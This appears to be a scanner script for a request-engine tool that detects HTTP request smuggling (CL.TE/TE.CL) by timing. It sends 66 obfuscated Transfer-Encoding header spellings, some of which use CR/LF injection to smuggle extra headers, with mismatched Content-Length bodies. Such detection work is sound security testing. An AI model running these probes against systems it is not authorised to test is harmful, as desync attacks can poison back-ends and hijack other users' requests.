// CL.TE / TE.CL detection by timeout (HTTP Request Smuggler): target.req is a POST without body, Content-Length or Transfer-Encoding, with %s alone on a header line; 66 Transfer-Encoding spellings go there. Keeps the first probe that timed out twice (label CL.TE or TE.CL, words = the header) and its answered control. base_input = timeout seconds (default 10).
fn queue_requests(target, wordlists) {
    let secs = if target.base_input == "" { 10 } else { parse_int(target.base_input) };
    let engine = request_engine(#{ endpoint: target.endpoint, concurrent_connections: 5, requests_per_connection: 1, timeout: secs, max_retries_per_request: 0, max_queue_size: 0 });
    engine.set_state("found", false);
    for te in spellings() { probe(engine, te, "synced"); }
}
// HTTP Request Smuggler's permutations that fit on the Transfer-Encoding line.
fn spellings() {
    let list = [
        "Transfer-Encoding: chunked",
        "Transfer Encoding: chunked",
        "Transfer-Encoding : chunked",
        "Foo: bar\r\n Transfer-Encoding: chunked",
        "Foo: bar\r\n\tTransfer-Encoding: chunked",
        "Transfer-Encoding:  chunked",
        "Transfer-Encoding:chunked",
        "Transfer-Encoding:\n chunked",
        "Transfer-Encoding:\r\n \r\n chunked",
        "Transfer-Encoding\n : chunked",
        "Foo: bar\rTransfer-Encoding: chunked",
        "Foo: bar\nTransfer-Encoding: chunked",
        "Transfer-Encoding: \n\x0bchunked",
        "Transfer-Encoding: \r\n\tchunked",
        "tRANSFER-ENCODING: chunked",
        "TRANSFER-ENCODING: chunked",
        "Foo: bar\r\n\rTransfer-Encoding: chunked",
        "Tra\rnsfer-Encoding: chunked",
        "Connection: Transfer-Encoding\r\nTransfer-Encoding: chunked",
        "Transfer-Encoding x: chunked",
        "Transfer\\Encoding: chunked",
        "Transfer-Encoding\x85: chunked",
        "Transfer-Encoding\xa0: chunked",
        "Transfer-Encoding\xad: chunked",
        "Transfer\xadEncoding: chunked",
        "Transfer-Encoding:\xffchunked",
        "Transfer-Encoding:\xa0chunked",
        "Transfer-Encoding: chunked, identity",
        "Transfer-Encoding: identity, chunked",
        "Content-Encoding: chunked",
        "Transfer-Encoding: \"chunked\"",
        "Transfer-Encoding: 'chunked'",
        "Transfer-Encoding: chunked\r\nTransfer-encoding: identity",
        "Transfer-Encoding: chunk",
        "Transfer-Encoding: identity\r\nTransfer-Encoding: chunked",
        "Transfer-Encoding: identity, chunked, identity",
        "Transfer-%45ncoding: chunked",
        "Transf\x82r-Encoding: chunked",
        "Transfer-Encoding: ch\x96nked",
        "Transfer-Encoding: =?iso-8859-1?B?Y2h1bmtlZA==?=",
        "Transfer-Encoding: =?UTF-8?B?Y2h1bmtlZA==?=",
        "Range: bytes=0-0\r\nTransfer-Encoding: chunked",
    ];
    for c in ["\x00", "\t", "\x0b", "\x0c", "\r", "\x7f"] {
        list.push("Transfer-Encoding:" + c + "chunked");
        list.push("Transfer-Encoding: " + c + "chunked");
        list.push("Transfer-Encoding: chunked" + c);
        list.push("Transfer-Encoding" + c + ": chunked");
    }
    list
}
// Queues one probe: the chunked body and the Content-Length its step declares.
fn probe(engine, te, step) {
    let ok = "3\r\nx=y\r\n0\r\n\r\n";
    let bad = "3\r\nx=y\r\n1\r\nZ\r\nQ\r\n\r\n";
    let body = ok;
    let length = ok.len();
    if step == "break" || step == "break again" { body = bad; length = bad.len(); }
    // Cut inside the 1-byte chunk: a back-end reading chunks waits for the rest.
    if step == "CL.TE" || step == "CL.TE again" { body = bad; length = bad.len() - 6; }
    // One byte past the last chunk: a back-end reading Content-Length waits for it.
    if step == "TE.CL" || step == "TE.CL again" { body = ok + "X"; length = ok.len() + 1; }
    let head = target.req.sub_string(0, target.req.index_of("\r\n\r\n"));
    engine.queue(head + "\r\nContent-Length: " + length + "\r\nConnection: close\r\n\r\n" + body, te, #{ label: step, fix_content_length: false });
}
fn handle_response(req, interesting) {
    let engine = req.engine;
    if engine.state("found") { return; }
    let te = req.words[0];
    let step = req.label;
    let timed_out = req.error == "timed out reading the response";
    if step == "synced" {
        if req.status != 0 { probe(engine, te, "break"); }
    } else if step == "break" {
        probe(engine, te, if timed_out { "TE.CL" } else { "CL.TE" });
    } else if step == "CL.TE" {
        // The TE.CL probe poisons a CL.TE back-end, so it only follows a CL.TE probe that was answered.
        probe(engine, te, if timed_out { "break again" } else { "TE.CL" });
    } else if step == "TE.CL" {
        if timed_out { probe(engine, te, "synced again"); }
    } else if step == "break again" || step == "synced again" {
        if req.status == 0 { return; }
        engine.set_state(te, req);
        probe(engine, te, if step == "break again" { "CL.TE again" } else { "TE.CL again" });
    } else if timed_out {
        engine.set_state("found", true);
        let kind = step.sub_string(0, 5);
        let control = engine.state(te);
        control.label = kind + " control";
        req.label = kind;
        table.add(control);
        table.add(req);
    }
}
